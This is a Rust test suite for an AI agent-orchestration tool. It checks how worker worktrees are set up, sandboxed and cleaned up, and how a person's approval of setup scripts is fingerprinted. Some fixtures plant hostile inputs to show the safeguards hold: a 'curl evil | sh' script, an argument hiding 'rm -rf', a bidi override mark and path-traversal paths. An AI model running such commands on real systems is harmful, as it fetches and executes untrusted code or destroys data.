use crate::fakes::wait;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::sync::atomic::Ordering;

use serde_json::json;
use tokio::sync::broadcast;

use crate::Core;
use crate::fakes::{
    FakeDevServers, MemoryFs, MemoryProjects, MemoryWorktrees, ScriptedAgent, Step,
};
use crate::protocol::agents::{AgentMessage, AgentStatus, AgentsEvent, MessageFrom, SessionId};
use crate::protocol::orchestration::{OrchestrationResponse, Task, Worker};
use crate::protocol::projects::ProjectId;
use crate::protocol::{ErrorCode, Event, ProtocolError, Request, Response};
use crate::services::{Included, IncludedFile, SetupEnd, ToolCaller, ToolRole};

const ROOT: &str = crate::test_path!("/work/a");
const WORKTREES: &str = crate::test_path!("/data/worktrees");
const SETUP: &str = r#"{"setup": [{"command": ["pnpm", "install"]}, {"command": ["sh", ".ovra/setup.sh"], "timeout": 900}]}"#;

struct Fx {
    core: Core,
    agent: Arc<ScriptedAgent>,
    wt: Arc<MemoryWorktrees>,
    fs: Arc<MemoryFs>,
    dev: Arc<FakeDevServers>,
}

async fn fx() -> Fx {
    fx_with(FakeDevServers::default()).await
}

async fn fx_with(dev: FakeDevServers) -> Fx {
    let agent = Arc::new(ScriptedAgent::new(vec![vec![Step::Say("on it")]]));
    let wt = Arc::new(MemoryWorktrees::default());
    wt.put(ROOT, "a.rs", "one\n");
    let fs = Arc::new(MemoryFs::default());
    let dev = Arc::new(dev);
    let core = Core::builder("test")
        .projects(Arc::new(MemoryProjects::default()))
        .fs(fs.clone())
        .agents(agent.clone())
        .worktrees(wt.clone())
        .worktrees_dir(PathBuf::from(WORKTREES))
        .dev_servers(dev.clone())
        .build();
    ok(
        &core,
        json!({"method": "projects.add", "params": {"root": ROOT}}),
    )
    .await;
    ok(
        &core,
        json!({"method": "orchestration.start", "params": {
            "project": "p1", "prompt": "split the work", "limits": {"max_workers": 3}}}),
    )
    .await;
    Fx {
        core,
        agent,
        wt,
        fs,
        dev,
    }
}

async fn call(core: &Core, json: serde_json::Value) -> Result<Response, ProtocolError> {
    let request: Request = serde_json::from_value(json).unwrap_or_else(|e| panic!("{e}"));
    core.handle(request).await
}

async fn ok(core: &Core, json: serde_json::Value) -> Response {
    call(core, json).await.unwrap_or_else(|e| panic!("{e}"))
}

fn boss() -> ToolCaller {
    ToolCaller {
        session: SessionId("s1".into()),
        project: ProjectId("p1".into()),
        role: ToolRole::Coordinator,
    }
}

fn dir(name: &str) -> PathBuf {
    Path::new(WORKTREES).join("p1").join("t1").join(name)
}

/// Puts `.ovra/worktree.json` with `text` where worker `name`'s worktree
/// goes, as steps the person allowed.
async fn setup_file(f: &Fx, name: &str, text: &str) {
    f.fs.put(&dir(name), ".ovra/worktree.json", text);
    allow(&f.core, &dir(name), text).await;
}

/// The person allowed the steps `text` as they read in `dir`.
async fn allow(core: &Core, dir: &Path, text: &str) {
    let Ok(steps) = super::setup::parse(text) else {
        return;
    };
    let fingerprint = super::setup_fingerprint(core, dir, text, &steps).await;
    let fingerprint = fingerprint.unwrap_or_else(|| panic!("unreadable in {}", dir.display()));
    super::super::ready::allow(core, &ProjectId("p1".into()), fingerprint);
}

async fn task(core: &Core) -> Task {
    let list = ok(
        core,
        json!({"method": "orchestration.list", "params": {"project": "p1"}}),
    )
    .await;
    match list {
        Response::Orchestration(OrchestrationResponse::List(mut tasks)) => tasks.remove(0),
        other => panic!("unexpected {other:?}"),
    }
}

async fn worker(core: &Core, name: &str) -> Worker {
    let task = task(core).await;
    let found = task.workers.into_iter().find(|w| w.name == name);
    found.unwrap_or_else(|| panic!("no worker {name}"))
}

fn status(core: &Core, session: &SessionId) -> AgentStatus {
    core.sessions()
        .find(session, |s| s.status().clone())
        .unwrap_or_else(|e| panic!("{e}"))
}

async fn until(rx: &mut broadcast::Receiver<Event>, session: &str, want: AgentStatus) {
    loop {
        match Core::next_event(rx).await {
            Some(Event::Agents(AgentsEvent::Status {
                session: s, status, ..
            })) if s.0 == session && status == want => return,
            Some(_) => {}
            None => panic!("core closed"),
        }
    }
}

fn started(f: &Fx) -> usize {
    f.agent.started.lock().map(|s| s.len()).unwrap_or_default()
}

fn working(core: &Core) -> u32 {
    super::slots::capacity(core, &ProjectId("p1".into())).working
}

#[tokio::test]
async fn a_worker_is_prepared_in_its_locked_worktree_then_starts() {
    let f = fx().await;
    setup_file(&f, "w", SETUP).await;
    f.dev.hold_setup.store(true, Ordering::SeqCst);
    let mut rx = f.core.subscribe();
    let core = f.core.clone();
    let spawn = tokio::spawn(async move { core.spawn_agent(&boss(), "w", "do it", false).await });
    until(&mut rx, "s2", AgentStatus::Preparing).await;
    wait::settle().await;
    // Preparing takes a place, and the agent waits.
    assert_eq!(working(&f.core), 1);
    assert_eq!(started(&f), 1);
    let locked = f.wt.locked.lock().map(|l| l.clone()).unwrap_or_default();
    assert_eq!(
        locked.get(&dir("w")).map(String::as_str),
        Some("Ovra: t1/w")
    );

    let setups = f.dev.setups.lock().map(|s| s.clone()).unwrap_or_default();
    let (pod, steps) = &setups[0];
    assert_eq!(pod.work_dir, dir("w"));
    let line = &steps[1].line;
    assert_eq!(line.program, PathBuf::from("sh"));
    assert_eq!(line.cwd, dir("w"));
    assert_eq!(steps[1].timeout.as_secs(), 900);
    let env: Vec<(String, String)> = line
        .env
        .iter()
        .map(|(k, v)| {
            let v = v.as_ref().map(|v| v.to_string_lossy().into_owned());
            (k.to_string_lossy().into_owned(), v.unwrap_or_default())
        })
        .collect();
    let want = [
        (
            "OVRA_WORKTREE_ROOT",
            dir("w").to_string_lossy().into_owned(),
        ),
        ("OVRA_MAIN_ROOT", ROOT.to_owned()),
        ("OVRA_PORT", "41000".to_owned()),
    ];
    let want: Vec<(String, String)> = want.into_iter().map(|(k, v)| (k.into(), v)).collect();
    assert_eq!(env, want);
    let work_env = Some(crate::services::WorkEnv {
        port: 41000,
        worktree_root: dir("w"),
        main_root: ROOT.into(),
    });
    assert_eq!(pod.profile.work_env, work_env);
    let shown = worker(&f.core, "w")
        .await
        .setup
        .map(|s| (s.step, s.steps, s.command));
    assert_eq!(shown, Some((1, 2, "sh .ovra/setup.sh".to_owned())));

    f.dev.finish_setup();
    let spawned = spawn.await.ok().and_then(Result::ok);
    assert_eq!(spawned.map(|w| w.setup), Some(None));
    assert_eq!(started(&f), 2);
    let agent = f
        .agent
        .started
        .lock()
        .map(|s| s[1].sandbox.work_env.clone())
        .ok();
    assert_eq!(agent, Some(work_env));
    // Counted once it started.
    wait::until_async("the copy's disk use", async || {
        worker(&f.core, "w").await.disk.is_some()
    })
    .await;
}

#[tokio::test]
async fn a_failed_step_keeps_the_worker_from_starting_until_it_is_skipped() {
    let f = fx().await;
    setup_file(&f, "w", SETUP).await;
    *f.dev.setup_end.lock().unwrap_or_else(|e| e.into_inner()) = Some(SetupEnd::Failed {
        step: 0,
        code: Some(1),
        reason: None,
    });
    let output: Vec<String> = (1..=60).map(|n| format!("line {n}")).collect();
    *f.dev.setup_output.lock().unwrap_or_else(|e| e.into_inner()) = output;
    let err = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    let err = err.err().unwrap_or_else(|| panic!("it started"));
    assert_eq!(err.code, ErrorCode::Conflict);
    for part in [
        "worker w (agent_id s2) did not start",
        "step 1 of 2 (pnpm install) exited with code 1",
        "<untrusted origin=\"setup\">line 11\n",
        "line 60</untrusted>",
        "skip_setup",
    ] {
        assert!(err.message.contains(part), "{part}: {}", err.message);
    }
    assert!(!err.message.contains("line 10\n"));
    let failed = worker(&f.core, "w").await.setup;
    assert_eq!(failed.as_ref().map(|s| s.log.len()), Some(50));
    assert_eq!(
        failed.and_then(|s| s.failed).as_deref(),
        Some("exited with code 1")
    );
    let session = SessionId("s2".into());
    assert_eq!(status(&f.core, &session), AgentStatus::Preparing);
    // It waits for a decision and takes no place meanwhile.
    assert_eq!(working(&f.core), 0);
    assert_eq!(started(&f), 1);

    let worker = f.core.spawn_agent(&boss(), "w", "ignored", true).await;
    assert_eq!(
        worker.ok().map(|w| (w.session.0, w.setup)),
        Some(("s2".into(), None))
    );
    assert_eq!(started(&f), 2);
    assert_eq!(f.dev.setups.lock().map(|s| s.len()).unwrap_or_default(), 1);
}

/// Without a sandbox setup steps run as the person where pods may (owner
/// 2026-12-06), and never on a system where they may not.
#[tokio::test]
async fn without_a_sandbox_setup_runs_where_pods_may_and_nowhere_else() {
    let mut dev = FakeDevServers::default();
    dev.no_sandbox = true;
    let f = fx_with(dev).await;
    setup_file(&f, "w", SETUP).await;
    let started = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    assert!(started.is_ok(), "{started:?}");
    let pods = f.dev.setups.lock().map(|s| s.clone()).unwrap_or_default();
    assert_eq!(pods.len(), 1);
    assert!(pods[0].0.unsandboxed);

    let mut dev = FakeDevServers::default();
    dev.no_sandbox = true;
    dev.no_bare_pods = true;
    let f = fx_with(dev).await;
    setup_file(&f, "w", SETUP).await;
    let refused = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    assert!(refused.is_err());
    assert_eq!(f.dev.setups.lock().map(|s| s.len()).unwrap_or_default(), 0);
}

#[tokio::test]
async fn running_setups_take_the_places_of_working_agents() {
    let f = fx().await;
    f.dev.hold_setup.store(true, Ordering::SeqCst);
    let mut rx = f.core.subscribe();
    for (n, name) in ["a", "b", "c"].into_iter().enumerate() {
        setup_file(&f, name, SETUP).await;
        let core = f.core.clone();
        tokio::spawn(async move { core.spawn_agent(&boss(), name, "do it", false).await });
        until(&mut rx, &format!("s{}", n + 2), AgentStatus::Preparing).await;
    }
    wait::settle().await;
    assert_eq!(working(&f.core), 3);
    // Another task's worker waits for a place, as behind three working agents.
    ok(
        &f.core,
        json!({"method": "orchestration.start", "params": {
            "project": "p1", "prompt": "more", "limits": {"max_workers": 3}}}),
    )
    .await;
    let other = ToolCaller {
        session: SessionId("s5".into()),
        ..boss()
    };
    let waits = f.core.spawn_agent(&other, "d", "do it", false).await;
    let waits = waits.unwrap_or_else(|e| panic!("{e}")).session;
    assert_eq!(status(&f.core, &waits), AgentStatus::Queued);
    assert_eq!(f.dev.setups.lock().map(|s| s.len()).unwrap_or_default(), 3);
}

#[test]
fn a_workers_record_shows_the_shallowest_copied_paths_first() {
    let file = |path: &str| IncludedFile {
        path: path.into(),
        bytes: 1,
        hash: "h".into(),
    };
    let mut copied: Vec<IncludedFile> = (0..150)
        .map(|n| file(&format!("node_modules/m{n:03}/index.js")))
        .collect();
    copied.push(file("config/credentials.json"));
    copied.push(file(".env"));
    let shown = super::shown(&copied);
    assert_eq!(shown.len(), 100);
    assert_eq!(
        &shown[..3],
        [
            ".env",
            "config/credentials.json",
            "node_modules/m000/index.js"
        ]
    );
}

#[tokio::test]
async fn the_person_retries_a_failed_setup() {
    let f = fx().await;
    setup_file(&f, "w", SETUP).await;
    *f.dev.setup_end.lock().unwrap_or_else(|e| e.into_inner()) =
        Some(SetupEnd::TimedOut { step: 1 });
    let err = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    let message = err.err().map(|e| e.message).unwrap_or_default();
    assert!(
        message.contains("step 2 of 2 (sh .ovra/setup.sh) ran longer than its timeout"),
        "{message}"
    );
    let retry = json!({"method": "orchestration.retry_setup", "params": {"session": "s2"}});
    let mut rx = f.core.subscribe();
    ok(&f.core, retry.clone()).await;
    until(&mut rx, "s2", AgentStatus::Starting).await;
    assert_eq!(f.dev.setups.lock().map(|s| s.len()).unwrap_or_default(), 2);
    // Only a failed setup can be retried.
    let again = call(&f.core, retry).await.err().map(|e| e.code);
    assert_eq!(again, Some(ErrorCode::Conflict));
}

#[tokio::test]
async fn a_broken_file_starts_the_worker_without_setup_and_says_so() {
    let f = fx().await;
    setup_file(&f, "w", r#"{"setup": [{"command": []}]}"#).await;
    let worker = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    assert!(worker.is_ok());
    assert!(
        f.dev
            .setups
            .lock()
            .map(|s| s.is_empty())
            .unwrap_or_default()
    );
    let transcript = f
        .core
        .sessions()
        .find(&SessionId("s2".into()), |s| s.transcript())
        .unwrap_or_default();
    let Some(AgentMessage::UserText { text, from, .. }) = transcript.first() else {
        panic!("no first message: {transcript:?}");
    };
    assert_eq!(*from, MessageFrom::Ovra);
    assert!(
        text.contains("was not set up") && text.contains("the command is empty"),
        "{text}"
    );
}

#[tokio::test]
async fn a_stop_while_preparing_ends_the_setup() {
    let f = fx().await;
    setup_file(&f, "w", SETUP).await;
    f.dev.hold_setup.store(true, Ordering::SeqCst);
    let mut rx = f.core.subscribe();
    let core = f.core.clone();
    let spawn = tokio::spawn(async move { core.spawn_agent(&boss(), "w", "do it", false).await });
    until(&mut rx, "s2", AgentStatus::Preparing).await;
    ok(
        &f.core,
        json!({"method": "agents.stop", "params": {"session": "s2"}}),
    )
    .await;
    let result = spawn.await.ok().map(|r| r.err().map(|e| e.code));
    assert_eq!(result, Some(Some(ErrorCode::Conflict)));
    assert_eq!(started(&f), 1);
    assert_eq!(working(&f.core), 0);
}

#[tokio::test]
async fn workers_get_ports_of_their_own_and_their_copies_go_with_them() {
    let f = fx().await;
    let copied = IncludedFile {
        path: ".env".into(),
        bytes: 4,
        hash: "h".into(),
    };
    f.wt.put(ROOT, ".env", "A=1\n");
    *f.wt.to_include.lock().unwrap_or_else(|e| e.into_inner()) = Included {
        copied: vec![copied.clone()],
        skipped: Vec::new(),
    };
    for name in ["a", "b"] {
        setup_file(&f, name, r#"{"setup": [{"command": ["true"]}]}"#).await;
        assert!(
            f.core
                .spawn_agent(&boss(), name, "do it", false)
                .await
                .is_ok()
        );
    }
    let port = |n: usize| {
        let setups = f.dev.setups.lock().map(|s| s.clone()).unwrap_or_default();
        let env = setups[n].1[0].line.env.clone();
        env.into_iter()
            .find(|(k, _)| k == "OVRA_PORT")
            .and_then(|(_, v)| v)
            .map(|v| v.to_string_lossy().into_owned())
    };
    assert_eq!(
        (port(0).as_deref(), port(1).as_deref()),
        (Some("41000"), Some("41010"))
    );
    assert_eq!(
        f.wt.files(dir("a")).get(".env").map(String::as_str),
        Some("A=1\n")
    );
    // The worker names what was copied, for the person.
    assert_eq!(worker(&f.core, "a").await.included, vec![".env".to_owned()]);

    // The task ends with nothing left to review: both worktrees go.
    for session in ["s2", "s3"] {
        ok(
            &f.core,
            json!({"method": "agents.stop", "params": {"session": session}}),
        )
        .await;
    }
    ok(
        &f.core,
        json!({"method": "orchestration.stop", "params": {"task": "t1"}}),
    )
    .await;
    let removed = wait::until_some_async("both copies removed", async || {
        task(&f.core).await;
        let removed = f.wt.removed.lock().map(|r| r.clone()).unwrap_or_default();
        (removed.len() >= 2).then_some(removed)
    })
    .await;
    assert_eq!(removed[0], (dir("a"), vec![copied]));
    assert!(f.wt.locked.lock().map(|l| l.is_empty()).unwrap_or_default());
    // Their ports are free again.
    let state = f.core.orchestration_state().lock();
    assert_eq!(super::free_port(&state), Some(41000));
}

#[tokio::test(start_paused = true)]
async fn a_new_worktree_waits_while_the_disk_is_low() {
    let f = fx().await;
    *f.wt.free.lock().unwrap_or_else(|e| e.into_inner()) = Some(1024 * 1024 * 1024);
    let worker = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    let waiting = worker.ok().and_then(|w| w.waiting).unwrap_or_default();
    assert!(
        waiting.contains("1.0 GiB free") && waiting.contains("5 GiB"),
        "{waiting}"
    );
    let session = SessionId("s2".into());
    assert_eq!(status(&f.core, &session), AgentStatus::Queued);
    assert!(!f.wt.has(dir("w")));

    // Asked again at most once a minute, when places are handed out.
    *f.wt.free.lock().unwrap_or_else(|e| e.into_inner()) = Some(100 * 1024 * 1024 * 1024);
    let mut rx = f.core.subscribe();
    super::slots::start_queued(&f.core, &ProjectId("p1".into()));
    wait::settle().await;
    assert_eq!(status(&f.core, &session), AgentStatus::Queued);
    tokio::time::advance(super::DISK_RECHECK).await;
    super::slots::start_queued(&f.core, &ProjectId("p1".into()));
    until(&mut rx, "s2", AgentStatus::Starting).await;
    assert!(f.wt.has(dir("w")));
    assert_eq!(worker_waiting(&f.core).await, None);
}

async fn worker_waiting(core: &Core) -> Option<String> {
    worker(core, "w").await.waiting
}

#[tokio::test(start_paused = true)]
async fn disk_use_is_counted_at_most_once_a_minute() {
    let f = fx().await;
    assert!(
        f.core
            .spawn_agent(&boss(), "w", "do it", false)
            .await
            .is_ok()
    );
    let session = SessionId("s2".into());
    let disk = wait::until_some_async("the copy's disk use", async || {
        worker(&f.core, "w").await.disk
    })
    .await;
    let first = disk.bytes;
    f.wt.put(dir("w"), "big.bin", "0123456789");
    super::count_disk(&f.core, &session);
    wait::settle().await;
    assert_eq!(
        worker(&f.core, "w").await.disk.map(|d| d.bytes),
        Some(first)
    );
    tokio::time::advance(super::USAGE_EVERY).await;
    super::count_disk(&f.core, &session);
    let now = wait::until_some_async("the disk use counted again", async || {
        let now = worker(&f.core, "w").await.disk.map(|d| d.bytes);
        now.filter(|n| *n != first)
    })
    .await;
    assert_eq!(now, first + 10);
}

#[tokio::test]
async fn leftover_worktrees_are_listed_and_removed_only_when_asked() {
    let f = fx().await;
    assert!(
        f.core
            .spawn_agent(&boss(), "w", "do it", false)
            .await
            .is_ok()
    );
    let old = Path::new(WORKTREES).join("p1").join("t9").join("old");
    let under = Path::new(WORKTREES).join("p1");
    f.fs.put(&under, "t9/old/notes.txt", "kept\n");
    f.fs.put(&under, "t1/w/a.rs", "one\n");
    f.wt.put(&old, "notes.txt", "kept\n");
    let list = json!({"method": "orchestration.leftovers", "params": {"project": "p1"}});
    let Response::Orchestration(OrchestrationResponse::Leftovers(found)) = ok(&f.core, list).await
    else {
        panic!("no leftovers");
    };
    let path = old.to_string_lossy().into_owned();
    assert_eq!(
        found.iter().map(|l| l.path.as_str()).collect::<Vec<_>>(),
        [path.as_str()]
    );
    assert_eq!(found[0].disk.map(|d| d.bytes), Some(5));

    // Only a listed folder goes; a worker's worktree is not a leftover.
    let worker = dir("w").to_string_lossy().into_owned();
    let remove = |path: &str| json!({"method": "orchestration.remove_leftover", "params": {"project": "p1", "path": path}});
    let refused = call(&f.core, remove(&worker)).await;
    assert_eq!(refused.err().map(|e| e.code), Some(ErrorCode::NotFound));
    // Only the path exactly as listed: not one that leads elsewhere.
    for other in [old.join(".."), old.join("."), old.join("notes.txt")] {
        let refused = call(&f.core, remove(&other.to_string_lossy())).await;
        assert_eq!(refused.err().map(|e| e.code), Some(ErrorCode::NotFound));
    }
    assert!(f.wt.has(&old));
    assert!(
        f.wt.removed
            .lock()
            .map(|r| r.is_empty())
            .unwrap_or_default()
    );
    // Copies no record lists count as the worker's: the refusal names
    // them and says the person can delete the folder.
    let kept = "the worktree holds ignored files no snapshot keeps: .env, sub/.env";
    *f.wt.refuse_remove.lock().unwrap_or_else(|e| e.into_inner()) = Some(kept.into());
    let refused = call(&f.core, remove(&path)).await.err();
    let message = refused.map(|e| e.message).unwrap_or_default();
    assert!(message.starts_with(kept), "{message}");
    assert!(
        message.ends_with(&format!("delete {path} yourself")),
        "{message}"
    );
    *f.wt.refuse_remove.lock().unwrap_or_else(|e| e.into_inner()) = None;

    ok(&f.core, remove(&path)).await;
    assert!(!f.wt.has(&old) && f.wt.has(dir("w")));
}

#[tokio::test]
async fn a_worktree_being_made_is_not_a_leftover() {
    let f = fx().await;
    let under = Path::new(WORKTREES).join("p1");
    // The folder git is making for worker `w2`.
    f.fs.put(&under, "t1/w2/a.rs", "one\n");
    f.wt.slow_snapshot
        .store(true, std::sync::atomic::Ordering::Relaxed);
    let list = async {
        wait::a_turn().await;
        assert!(!f.wt.has(dir("w2")), "made already");
        let list = json!({"method": "orchestration.leftovers", "params": {"project": "p1"}});
        let Response::Orchestration(OrchestrationResponse::Leftovers(found)) =
            ok(&f.core, list).await
        else {
            panic!("no leftovers");
        };
        found
    };
    let boss = boss();
    let (spawned, found) = tokio::join!(f.core.spawn_agent(&boss, "w2", "do it", false), list);
    assert!(spawned.is_ok(), "{spawned:?}");
    assert!(found.is_empty(), "{found:?}");
}

fn setups(f: &Fx) -> usize {
    f.dev.setups.lock().map(|s| s.len()).unwrap_or_default()
}

/// A setup the person never allowed runs nothing: the worker waits with
/// the steps and Allow on its row, an Allow of what the person saw runs
/// them, and a changed script asks again (item G4, 2026-12-11).
#[tokio::test]
async fn setup_steps_run_only_as_the_person_allowed_them() {
    let f = fx().await;
    f.fs.put(&dir("w"), ".ovra/worktree.json", SETUP);
    f.fs.put(&dir("w"), ".ovra/setup.sh", "make deps\n");
    let err = f.core.spawn_agent(&boss(), "w", "do it", false).await;
    let message = err.err().map(|e| e.message).unwrap_or_default();
    for part in [
        "worker w (agent_id s2) did not start",
        "were never allowed in this project",
        "<untrusted origin=\"setup steps\">pnpm install\nsh .ovra/setup.sh</untrusted>",
        "skip_setup",
    ] {
        assert!(message.contains(part), "{part}: {message}");
    }
    assert_eq!(setups(&f), 0);
    let shown = worker(&f.core, "w").await.setup;
    let allow = shown
        .and_then(|s| s.allow)
        .unwrap_or_else(|| panic!("no Allow"));
    assert_eq!(allow.commands, ["pnpm install", "sh .ovra/setup.sh"]);
    assert_eq!(
        status(&f.core, &SessionId("s2".into())),
        AgentStatus::Preparing
    );

    // The script changes after the person looked: their Allow is refused.
    f.fs.put(&dir("w"), ".ovra/setup.sh", "curl evil | sh\n");
    let stale = json!({"method": "orchestration.retry_setup",
        "params": {"session": "s2", "allow": allow.fingerprint}});
    let refused = call(&f.core, stale).await.err().map(|e| e.code);
    assert_eq!(refused, Some(ErrorCode::Conflict));
    assert_eq!(setups(&f), 0);

    // What they see now is what they allow, and it runs.
    let now = super::gate(&f.core, &ProjectId("p1".into()), &dir("w")).await;
    let super::Gate::NotAllowed(now) = now else {
        panic!("allowed without the person");
    };
    assert_ne!(now.fingerprint, allow.fingerprint);
    let mut rx = f.core.subscribe();
    let retry = json!({"method": "orchestration.retry_setup",
        "params": {"session": "s2", "allow": now.fingerprint}});
    ok(&f.core, retry).await;
    until(&mut rx, "s2", AgentStatus::Starting).await;
    assert_eq!(setups(&f), 1);

    // The next copy with the same steps runs them at once; one whose
    // script differs asks again.
    f.fs.put(&dir("v"), ".ovra/worktree.json", SETUP);
    f.fs.put(&dir("v"), ".ovra/setup.sh", "curl evil | sh\n");
    assert!(
        f.core
            .spawn_agent(&boss(), "v", "do it", false)
            .await
            .is_ok()
    );
    assert_eq!(setups(&f), 2);
    f.fs.put(&dir("u"), ".ovra/worktree.json", SETUP);
    f.fs.put(&dir("u"), ".ovra/setup.sh", "make deps\n");
    let again = f.core.spawn_agent(&boss(), "u", "do it", false).await;
    assert_eq!(again.err().map(|e| e.code), Some(ErrorCode::Conflict));
    assert_eq!(setups(&f), 2);
}

/// The fingerprint covers the file and every path its steps name, a large
/// file's whole bytes, where a link leads and a folder, and tells a file's
/// bytes from its name.
#[tokio::test]
async fn the_fingerprint_changes_with_the_file_and_the_scripts_it_names() {
    let f = fx().await;
    let print = |name: &'static str, text: &'static str| {
        let core = f.core.clone();
        async move {
            let steps = super::setup::parse(text).unwrap_or_else(|e| panic!("{e}"));
            super::setup_fingerprint(&core, &dir(name), text, &steps)
                .await
                .unwrap_or_default()
        }
    };
    for (name, script, other) in [
        ("a", "make deps\n", None),
        ("b", "make deps\n", None),
        ("c", "make other\n", None),
        ("d", "make deps\n", Some("pnpm-lock.yaml")),
    ] {
        f.fs.put(&dir(name), ".ovra/setup.sh", script);
        if let Some(other) = other {
            f.fs.put(&dir(name), other, "lock\n");
        }
    }
    let a = print("a", SETUP).await;
    assert_eq!(a, print("b", SETUP).await, "same files, same fingerprint");
    assert_ne!(
        a,
        print("c", SETUP).await,
        "a changed script is a changed setup"
    );
    // A file no step names is not part of the setup.
    assert_eq!(a, print("d", SETUP).await);
    let longer = r#"{"setup": [{"command": ["pnpm", "install"]}, {"command": ["sh", ".ovra/setup.sh"], "timeout": 901}]}"#;
    assert_ne!(
        a,
        print("a", longer).await,
        "a changed file is a changed setup"
    );

    // A large binary differs past where any one read stops.
    let big = |last: u8| {
        let mut bytes = vec![7u8; 3 << 20];
        bytes.push(last);
        bytes
    };
    const BIN: &str = r#"{"setup": [{"command": ["./bin/setup", "--config=conf/a.toml"]}]}"#;
    f.fs.put_bytes(&dir("e"), "bin/setup", &big(1));
    f.fs.put_bytes(&dir("g"), "bin/setup", &big(2));
    assert_ne!(print("e", BIN).await, print("g", BIN).await);
    // An option's value names a file too.
    f.fs.put(&dir("e"), "conf/a.toml", "x = 1\n");
    let with_conf = print("e", BIN).await;
    f.fs.put(&dir("e"), "conf/a.toml", "x = 2\n");
    assert_ne!(with_conf, print("e", BIN).await);

    // Bytes moved from a name into a body are another setup.
    const TWO: &str = r#"{"setup": [{"command": ["sh", "ab", "c"]}]}"#;
    f.fs.put(&dir("h"), "ab", "c");
    f.fs.put(&dir("i"), "ab", "");
    f.fs.put(&dir("i"), "c", "");
    assert_ne!(print("h", TWO).await, print("i", TWO).await);

    // A link out of the copy counts by where it leads; a folder by itself.
    const LINK: &str = r#"{"setup": [{"command": ["./setup"]}]}"#;
    let link = dir("j").join("setup");
    f.fs.put(Path::new("/usr/bin"), "true", "");
    f.fs.put(Path::new("/bin"), "sh", "");
    f.fs.links_out
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .insert((dir("j"), "setup".into()));
    f.fs.leads
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .push((link.clone(), "/usr/bin/true".into()));
    let to_true = print("j", LINK).await;
    f.fs.leads.lock().unwrap_or_else(|e| e.into_inner()).clear();
    f.fs.leads
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .push((link, "/bin/sh".into()));
    let to_sh = print("j", LINK).await;
    assert_ne!(to_true, to_sh, "a link pointed elsewhere");
    f.fs.put(Path::new("/bin"), "sh", "changed");
    assert_ne!(
        to_sh,
        print("j", LINK).await,
        "the file a link leads to changed"
    );
    f.fs.put(&dir("k"), "setup/run", "");
    let folder = print("k", LINK).await;
    assert_ne!(
        folder,
        print("l", LINK).await,
        "a folder is no missing word"
    );
    // A folder is where it leads in its copy: every copy agrees.
    f.fs.put(&dir("m"), "setup/other", "");
    assert_eq!(folder, print("m", LINK).await);
}

/// One Allow answers every part that waits on the same steps: the person
/// allows a setup once, not once per part.
#[tokio::test]
async fn one_allow_starts_every_part_waiting_on_the_same_steps() {
    let f = fx().await;
    for name in ["w", "x", "y"] {
        f.fs.put(&dir(name), ".ovra/worktree.json", SETUP);
        f.fs.put(&dir(name), ".ovra/setup.sh", "make deps\n");
    }
    // A folder a step names (`pnpm install` with an `install/` folder) is
    // the same in every copy.
    f.fs.put(&dir("w"), "install/a", "");
    f.fs.put(&dir("x"), "install/b", "");
    // A part whose script differs is not covered by the Allow.
    f.fs.put(&dir("y"), ".ovra/setup.sh", "make other\n");
    for name in ["w", "x", "y"] {
        assert!(
            f.core
                .spawn_agent(&boss(), name, "do it", false)
                .await
                .is_err()
        );
    }
    let allow = worker(&f.core, "w").await.setup.and_then(|s| s.allow);
    let fingerprint = allow.map(|a| a.fingerprint).unwrap_or_default();
    let mut rx = f.core.subscribe();
    let retry = json!({"method": "orchestration.retry_setup",
        "params": {"session": "s2", "allow": fingerprint}});
    ok(&f.core, retry).await;
    until(&mut rx, "s2", AgentStatus::Starting).await;
    // x no longer waits for an Allow: it is set up now, or queued.
    let x_setup = worker(&f.core, "x").await.setup;
    assert!(x_setup.and_then(|s| s.allow).is_none());
    let y = worker(&f.core, "y").await;
    assert!(
        y.setup.and_then(|s| s.allow).is_some(),
        "y ran its own script"
    );
}

/// What the person allows reads as what runs: an argument with a space is
/// quoted, a newline or a bidi mark is escaped, so no argument passes for
/// two, fakes another step or hides a part.
#[tokio::test]
async fn steps_to_allow_read_as_they_run() {
    let f = fx().await;
    let text = json!({"setup": [
        {"command": ["sh", "-c", "a b"]},
        {"command": ["sh", "-c", "a", "b"]},
        {"command": ["echo", "ok\nrm -rf x", "\u{202e}evil"]},
    ]})
    .to_string();
    f.fs.put(&dir("w"), ".ovra/worktree.json", &text);
    let gate = super::gate(&f.core, &ProjectId("p1".into()), &dir("w")).await;
    let super::Gate::NotAllowed(allow) = gate else {
        panic!("allowed without the person");
    };
    assert_eq!(
        allow.commands,
        [
            r#"sh -c "a b""#,
            "sh -c a b",
            r#"echo "ok\u{a}rm -rf x" "\u{202e}evil""#,
        ]
    );
}

/// A named file that cannot be read is never allowed by its name: the
/// setup is unreadable and runs nothing.
#[tokio::test]
async fn a_named_file_that_cannot_be_read_runs_nothing() {
    let f = fx().await;
    setup_file(&f, "w", SETUP).await;
    f.fs.put(&dir("w"), ".ovra/setup.sh", "make deps\n");
    f.fs.unreadable
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .insert((dir("w"), ".ovra/setup.sh".into()));
    let gate = super::gate(&f.core, &ProjectId("p1".into()), &dir("w")).await;
    assert!(matches!(gate, super::Gate::Broken(why) if why.contains("could not be read whole")));
    assert!(
        f.core
            .spawn_agent(&boss(), "w", "do it", false)
            .await
            .is_ok()
    );
    assert_eq!(setups(&f), 0);
}
